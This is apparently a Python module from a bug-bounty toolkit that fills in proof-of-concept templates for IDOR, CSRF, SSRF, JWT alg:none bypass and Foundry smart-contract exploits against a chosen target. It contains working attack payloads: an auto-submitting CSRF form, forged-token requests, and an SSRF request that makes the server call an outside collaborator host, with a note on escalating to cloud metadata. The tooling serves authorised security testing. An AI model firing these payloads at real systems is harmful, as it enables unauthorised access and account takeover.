"""PoC scaffold library - turn a confirmed finding into a runnable proof fast.

Each scaffold is a starting point you fill in and VERIFY. A PoC is evidence only
when it actually runs and demonstrates impact.
"""
from __future__ import annotations

TEMPLATES = {
    "idor": """# IDOR / BOLA PoC - account B reads account A's object
# As account A, create the object and note its id (A_ID).
# Then, with account B's session, request A's object:

curl -s '{base}/{path}' \\
  -H 'Authorization: Bearer <ACCOUNT_B_TOKEN>' \\
  -H 'X-HackerOne-Research: {handle}'

# IMPACT: B receives A's data (show the leaked fields: email, order, PII).
# Expected-safe behavior: 403/404. A 200 with A's data = the bug.
""",
    "csrf": """<!-- CSRF PoC - host this and open while logged in as the victim -->
<html><body>
  <form action="{base}/{path}" method="POST">
    <input type="hidden" name="{param}" value="{value}">
  </form>
  <script>document.forms[0].submit()</script>
</body></html>
<!-- IMPACT: the state-changing action executes without the victim's intent.
     Only valid if the endpoint lacks CSRF protection AND is sensitive. -->
""",
    "ssrf": """# SSRF PoC - make the server fetch an attacker-controlled URL
# Use your OOB collaborator so a blind hit is provable.

curl -s '{base}/{path}' \\
  -H 'X-HackerOne-Research: {handle}' \\
  --data '{{"url":"http://{collaborator}/ssrf-{token}"}}'

# IMPACT: a DNS/HTTP hit at your collaborator from the target's infra proves SSRF.
# Escalation (only if in scope): cloud metadata, internal services.
""",
    "jwt-none": """# JWT alg:none / signature-bypass PoC
# Forge a token with harness.authflow.forge_jwt_none(<your_token>, {{"role":"admin"}})
# then send it and show the server accepts it:

curl -s '{base}/{path}' \\
  -H 'Authorization: Bearer <FORGED_TOKEN>' \\
  -H 'X-HackerOne-Research: {handle}'

# IMPACT: the server honors a token it never signed -> auth bypass / privesc.
""",
    "foundry": """// Foundry PoC - test/PoC.t.sol  (run: forge test --match-test testPoC -vvv)
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";
import "../src/{contract_file}";

contract PoC is Test {{
    {contract} target;
    address attacker = address(0xBAD);
    address victim   = address(0xA11CE);

    function setUp() public {{
        target = new {contract}();
        // seed state: victim deposits / owns something
    }}

    function testPoC() public {{
        // 1. snapshot the invariant that should hold
        // 2. perform the attacker action
        vm.prank(attacker);
        // target.vulnerableCall(...);
        // 3. assert the invariant is broken (impact proven)
        // assertEq(..., ..., "invariant broken: funds drained / privilege gained");
    }}
}}
""",
}


def scaffold(kind: str, **params) -> str:
    if kind not in TEMPLATES:
        raise ValueError(f"unknown PoC kind: {kind}. have: {', '.join(TEMPLATES)}")
    defaults = {"base": "https://TARGET", "path": "PATH", "param": "PARAM",
                "value": "VALUE", "handle": "ghostshell", "collaborator": "COLLAB.oast.site",
                "token": "T", "contract": "Target", "contract_file": "Target.sol"}
    return TEMPLATES[kind].format(**{**defaults, **params})


def kinds() -> list[str]:
    return list(TEMPLATES)
